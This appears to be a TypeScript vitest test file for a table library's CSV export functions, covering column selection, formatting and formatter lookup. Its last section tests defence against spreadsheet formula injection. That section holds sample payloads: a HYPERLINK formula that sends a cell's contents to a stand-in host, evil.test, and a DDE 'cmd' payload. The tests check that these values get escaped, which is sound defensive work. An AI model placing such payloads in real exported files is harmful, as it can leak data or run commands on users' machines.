import { describe, expect, it } from "vitest";
import { buildColumns } from "../columns/ColumnBuilder";
import { createColumnHelper } from "../columns/helper";
import type { TableColumnDefs } from "../types/column";
import {
  defineExportFormatter, escapeSpreadsheetFormula, exportFormatters, extractExportData, extractRowValues, formatExportValue,
  formatRowForExport, formatValueForExport, resolveExportFormatter, toCsv,
} from "./exportData";

interface Row extends Record<string, unknown> {
  idx: number;
  name: string;
  supplier: { name: string } | null;
  created_at: string;
}

function columns(): TableColumnDefs<Row> {
  const h = createColumnHelper<Row>();
  return buildColumns([
    h.number({ key: "idx", header: "번호" }),
    h.text({ key: "name", header: "품명" }),
    h.text({ key: "supplier.name", header: "공급처" }),
    h.date({ key: "created_at", header: "생성일" }),
    h.text({ key: "memo", header: "메모" }).setVisibility({ column: "hidden" }),
    h.text({ key: "ghost", header: "" }).setVisibility({ column: "never" }),
    { id: "koko-select", header: "" },
  ]);
}

const rows: Row[] = [
  { idx: 1, name: "샤워기, 대", supplier: { name: "도담" }, created_at: "2026-01-02" },
  { idx: 2, name: 'He said "hi"', supplier: null, created_at: "2026-01-03" },
];

describe("extractExportData — 인스턴스 없이 컬럼 정의 + 행", () => {
  it("never·display·기본 숨김 컬럼을 빼고 headers/columnKeys/rows 를 낸다", () => {
    const data = extractExportData({ columns: columns(), rows });
    expect(data.headers).toEqual(["번호", "품명", "공급처", "생성일"]);
    expect(data.columnKeys).toEqual(["idx", "name", "supplier.name", "created_at"]);
    expect(data.rows).toBe(rows);
  });

  it("columnVisibility / columnOrder 를 주면 그 상태를 따른다", () => {
    const data = extractExportData({
      columns: columns(), rows,
      columnVisibility: { idx: false, memo: true },
      columnOrder: ["created_at", "name"],
    });
    // visibility 맵이 주어지면 meta.visibility 대신 그 맵을 본다 — memo 가 살아난다
    expect(data.columnKeys).toEqual(["created_at", "name", "supplier.name", "memo"]);
  });
});

describe("extractRowValues / formatValueForExport (기존 규칙)", () => {
  it("점 경로를 지원하고 중간이 null 이면 undefined", () => {
    expect(extractRowValues(rows[0]!, ["idx", "supplier.name"])).toEqual([1, "도담"]);
    expect(extractRowValues(rows[1]!, ["supplier.name"])).toEqual([undefined]);
  });

  it("null/undefined 는 빈 문자열, Date 는 ko-KR 날짜, 객체는 JSON", () => {
    expect(formatValueForExport(null)).toBe("");
    expect(formatValueForExport(undefined)).toBe("");
    expect(formatValueForExport(new Date(2026, 0, 2))).toBe(new Date(2026, 0, 2).toLocaleDateString("ko-KR"));
    expect(formatValueForExport({ a: 1 })).toBe('{"a":1}');
    expect(formatValueForExport(12)).toBe("12");
  });
});

describe("toCsv", () => {
  const data = extractExportData({ columns: columns(), rows });

  it("기본: BOM + 모든 필드 따옴표 + CRLF, 따옴표는 두 번 써서 이스케이프", () => {
    const csv = toCsv(data);
    expect(csv.startsWith("﻿")).toBe(true);
    expect(csv.slice(1).split("\r\n")).toEqual([
      '"번호","품명","공급처","생성일"',
      '"1","샤워기, 대","도담","2026-01-02"',
      '"2","He said ""hi""","","2026-01-03"',
    ]);
  });

  it("quoteStrings:false 면 필요한 필드만 감싼다, 구분자·헤더·BOM 옵션", () => {
    const csv = toCsv(data, { quoteStrings: false, bom: false, showColumnHeaders: false, fieldSeparator: ";", lineEnding: "\n" });
    expect(csv).toBe(['1;샤워기, 대;도담;2026-01-02', '2;"He said ""hi""";;2026-01-03'].join("\n"));
  });

  it("format 으로 값 포맷을 바꿀 수 있다", () => {
    const csv = toCsv(data, { bom: false, showColumnHeaders: false, format: (v, key) => (key === "idx" ? `#${v}` : String(v ?? "")) });
    expect(csv.split("\r\n")[0]).toBe('"#1","샤워기, 대","도담","2026-01-02"');
  });
});

describe("export 포맷터 레지스트리", () => {
  const won = defineExportFormatter({
    id: "won",
    when: (column) => column.id === "idx",
    format: (value) => `${Number(value).toLocaleString("ko-KR")}원`,
  });
  const dateDef = defineExportFormatter({
    id: "date",
    format: (value) => (typeof value === "string" ? value.replace(/-/g, ".") : formatValueForExport(value)),
  });

  it("내장 세트는 dataType 별로 등록돼 있고 기본 규칙(formatValueForExport)과 같은 값을 낸다", () => {
    expect(exportFormatters.list().map((d) => d.id)).toEqual(["text", "number", "date", "datetime", "boolean", "enum", "select"]);
    const data = extractExportData({ columns: columns(), rows });
    expect(data.columns?.map((c) => c.dataType)).toEqual(["number", "text", "text", "date"]);
    expect(formatExportValue(12, data.columns![0]!)).toBe("12");
    expect(formatExportValue(null, data.columns![1]!)).toBe("");
    expect(formatExportValue(new Date(2026, 0, 2), data.columns![3]!)).toBe(new Date(2026, 0, 2).toLocaleDateString("ko-KR"));
  });

  it("when 이 참인 정의가 dataType 일치보다 먼저고, 없으면 dataType, 그것도 없으면 기본 규칙", () => {
    const registry = exportFormatters.with({ add: [won, dateDef] });
    const data = extractExportData({ columns: columns(), rows });
    const [idx, name, , created] = data.columns!;
    expect(resolveExportFormatter(idx!, registry)?.id).toBe("won");
    expect(resolveExportFormatter(name!, registry)?.id).toBe("text");
    expect(resolveExportFormatter(created!, registry)?.id).toBe("date");
    expect(resolveExportFormatter({ id: "x", header: "x" }, registry)).toBeUndefined();
    expect(formatRowForExport(rows[0]!, data, registry)).toEqual(["1원", "샤워기, 대", "도담", "2026.01.02"]);
  });

  it("toCsv 는 formatters 옵션(배열·레지스트리)으로 값을 찍고, format 옵션이 있으면 그것이 우선한다", () => {
    const data = extractExportData({ columns: columns(), rows });
    const lines = toCsv(data, { bom: false, formatters: [won, dateDef] }).split("\r\n");
    expect(lines[1]).toBe('"1원","샤워기, 대","도담","2026.01.02"');
    const explicit = toCsv(data, { bom: false, formatters: [won], format: (v) => String(v ?? "-") }).split("\r\n");
    expect(explicit[1]).toBe('"1","샤워기, 대","도담","2026-01-02"');
  });
});

describe("CSV 수식 주입 방어 (escapeFormulas)", () => {
  const evilRows: Row[] = [
    { idx: -5, name: '=HYPERLINK("http://evil.test/?x="&A1,"click")', supplier: { name: "+cmd|' /C calc'!A0" }, created_at: "@SUM(1+1)" },
    { idx: 3, name: "-1,234.50", supplier: { name: "\t=1+1" }, created_at: "-" },
    { idx: 4, name: "+82-10-1234-5678", supplier: { name: "-2+3" }, created_at: "2026-01-02" },
  ];

  it("= + - @ 탭·CR 로 시작하는 글자 셀은 앞에 ' 를 붙이고, 숫자 값·숫자 모양 글자·부호 한 글자는 그대로 둔다", () => {
    const data = extractExportData({ columns: columns(), rows: evilRows });
    const lines = toCsv(data, { bom: false, showColumnHeaders: false }).split("\r\n");
    expect(lines[0]).toBe('"-5","\'=HYPERLINK(""http://evil.test/?x=""&A1,""click"")","\'+cmd|\' /C calc\'!A0","\'@SUM(1+1)"');
    expect(lines[1]).toBe('"3","-1,234.50","\'\t=1+1","-"');
    expect(lines[2]).toBe('"4","\'+82-10-1234-5678","\'-2+3","2026-01-02"');
  });

  it("헤더(가상 열 이름 등 사용자 입력)와 format 옵션 결과도 거른다", () => {
    const data = { headers: ["=1+1", "금액"], columnKeys: ["a", "b"], rows: [{ a: "x", b: -10 }] };
    const lines = toCsv(data, { bom: false, format: (v, key) => (key === "a" ? "@evil" : `${v}원`) }).split("\r\n");
    expect(lines).toEqual(['"\'=1+1","금액"', '"\'@evil","-10원"']);
  });

  it("escapeFormulas: false 로 끌 수 있다 (예전 출력)", () => {
    const data = extractExportData({ columns: columns(), rows: evilRows });
    const lines = toCsv(data, { bom: false, showColumnHeaders: false, escapeFormulas: false }).split("\r\n");
    expect(lines[0]).toBe('"-5","=HYPERLINK(""http://evil.test/?x=""&A1,""click"")","+cmd|\' /C calc\'!A0","@SUM(1+1)"');
  });

  it("escapeSpreadsheetFormula — XLSX/TSV 어댑터용 단일 함수", () => {
    expect(escapeSpreadsheetFormula("=cmd")).toBe("'=cmd");
    expect(escapeSpreadsheetFormula("\rfoo")).toBe("'\rfoo");
    expect(escapeSpreadsheetFormula("-12.5%")).toBe("-12.5%");
    expect(escapeSpreadsheetFormula("+3")).toBe("+3");
    expect(escapeSpreadsheetFormula("-1e-3")).toBe("-1e-3");
    expect(escapeSpreadsheetFormula("샤워기")).toBe("샤워기");
    expect(escapeSpreadsheetFormula("")).toBe("");
  });
});
